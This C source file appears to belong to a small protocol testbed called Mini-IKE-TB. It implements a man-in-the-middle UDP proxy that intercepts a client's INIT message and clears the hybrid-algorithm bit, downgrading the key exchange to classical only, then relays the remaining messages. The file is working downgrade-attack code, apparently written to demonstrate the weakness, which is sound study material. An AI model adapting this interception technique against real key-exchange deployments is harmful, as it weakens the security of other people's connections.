/*
 * Mini-IKE-TB — MITM Downgrade Proxy
 *
 * Sits between client and server.  Intercepts the INIT message and
 * strips the hybrid algorithm bit so the server believes the client
 * only supports classical key exchange.
 *
 * Topology:
 *
 *   Client  ──UDP──►  MITM (:4501)  ──UDP──►  Server (:4500)
 *           ◄──────           ◄──────
 *
 * The proxy simply relays RESP and AUTH untouched.  Only the first
 * message (INIT) is modified.
 *
 * Usage:
 *   ./mitm [listen_port] [server_ip] [server_port]
 *
 * Defaults: listen 4501, forward to 127.0.0.1:4500
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <stdint.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/in.h>

/* Duplicate the minimal definitions we need so the proxy builds
 * independently (no dependency on core/).                            */

#define ALGO_CLASSICAL 0x01
#define ALGO_HYBRID    0x02

typedef struct __attribute__((packed)) {
    uint8_t version;
    uint8_t supported_algos;
    uint8_t pubkey[32];
    uint8_t nonce[32];
} init_msg_t;

/* ── helpers ────────────────────────────────────────────────────────── */

static void hex_line(const char *label, const uint8_t *d, int n)
{
    printf("  %-22s: ", label);
    for (int i = 0; i < n; i++) printf("%02x", d[i]);
    putchar('\n');
}

/* ── main ───────────────────────────────────────────────────────────── */

int main(int argc, char *argv[])
{
    uint16_t    listen_port = 4501;
    const char *server_ip   = "127.0.0.1";
    uint16_t    server_port = 4500;

    if (argc >= 2) listen_port = (uint16_t)atoi(argv[1]);
    if (argc >= 3) server_ip   = argv[2];
    if (argc >= 4) server_port = (uint16_t)atoi(argv[3]);

    printf("═══════════════════════════════════════════════════════\n");
    printf("  Mini-IKE-TB  ·  MITM DOWNGRADE PROXY\n");
    printf("  Listening on 0.0.0.0:%u\n", listen_port);
    printf("  Forwarding to %s:%u\n", server_ip, server_port);
    printf("═══════════════════════════════════════════════════════\n\n");

    /* ── bind listener ────────────────────────────────────────────── */

    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    if (fd < 0) { perror("socket"); return 1; }

    int opt = 1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    struct sockaddr_in bind_addr = {
        .sin_family      = AF_INET,
        .sin_addr.s_addr = htonl(INADDR_ANY),
        .sin_port        = htons(listen_port),
    };
    if (bind(fd, (struct sockaddr *)&bind_addr, sizeof(bind_addr)) < 0) {
        perror("bind");
        close(fd);
        return 1;
    }

    /* ── prepare server address ───────────────────────────────────── */

    struct sockaddr_in server_addr;
    memset(&server_addr, 0, sizeof(server_addr));
    server_addr.sin_family = AF_INET;
    server_addr.sin_port   = htons(server_port);
    inet_pton(AF_INET, server_ip, &server_addr.sin_addr);

    /* ── phase 1: intercept INIT ──────────────────────────────────── */

    uint8_t buf[2048];
    struct sockaddr_in client_addr;
    socklen_t clen = sizeof(client_addr);

    printf("[MITM] Waiting for INIT from client...\n");
    ssize_t n = recvfrom(fd, buf, sizeof(buf), 0,
                         (struct sockaddr *)&client_addr, &clen);
    if (n < (ssize_t)sizeof(init_msg_t)) {
        fprintf(stderr, "[!] short packet (%zd bytes)\n", n);
        close(fd);
        return 1;
    }

    init_msg_t *init = (init_msg_t *)buf;

    printf("[MITM] Received INIT (%zd bytes)\n", n);
    printf("[MITM] Original supported_algos: 0x%02x (classical%s)\n",
           init->supported_algos,
           (init->supported_algos & ALGO_HYBRID) ? " + hybrid" : "");

    /* ── THE ATTACK: strip hybrid bit ─────────────────────────────── */

    if (init->supported_algos & ALGO_HYBRID) {
        printf("\n");
        printf("  ╔═════════════════════════════════════════════════╗\n");
        printf("  ║  ⚠  ATTACK: stripping ALGO_HYBRID bit!         ║\n");
        printf("  ╚═════════════════════════════════════════════════╝\n\n");
        init->supported_algos &= (uint8_t)~ALGO_HYBRID;
    }

    printf("[MITM] Modified  supported_algos: 0x%02x (classical only)\n",
           init->supported_algos);

    /* Forward modified INIT to server */
    printf("[MITM] Forwarding INIT → server %s:%u\n",
           server_ip, server_port);
    sendto(fd, buf, (size_t)n, 0,
           (struct sockaddr *)&server_addr, sizeof(server_addr));

    /* ── phase 2: relay RESP back to client ───────────────────────── */

    struct sockaddr_in from;
    socklen_t flen = sizeof(from);

    printf("[MITM] Waiting for RESP from server...\n");
    n = recvfrom(fd, buf, sizeof(buf), 0,
                 (struct sockaddr *)&from, &flen);
    if (n <= 0) { perror("recvfrom RESP"); close(fd); return 1; }

    printf("[MITM] Received RESP (%zd bytes), relaying to client\n", n);
    hex_line("selected_algo", buf, 1);

    sendto(fd, buf, (size_t)n, 0,
           (struct sockaddr *)&client_addr, clen);

    /* ── phase 3: relay AUTH back to server ────────────────────────── */

    printf("[MITM] Waiting for AUTH from client...\n");
    flen = sizeof(from);
    n = recvfrom(fd, buf, sizeof(buf), 0,
                 (struct sockaddr *)&from, &flen);
    if (n <= 0) { perror("recvfrom AUTH"); close(fd); return 1; }

    printf("[MITM] Received AUTH (%zd bytes), relaying to server\n", n);
    hex_line("auth_tag", buf, (n > 32) ? 32 : (int)n);

    sendto(fd, buf, (size_t)n, 0,
           (struct sockaddr *)&server_addr, sizeof(server_addr));

    printf("\n[MITM] Done — all three messages relayed.\n");

    close(fd);
    return 0;
}
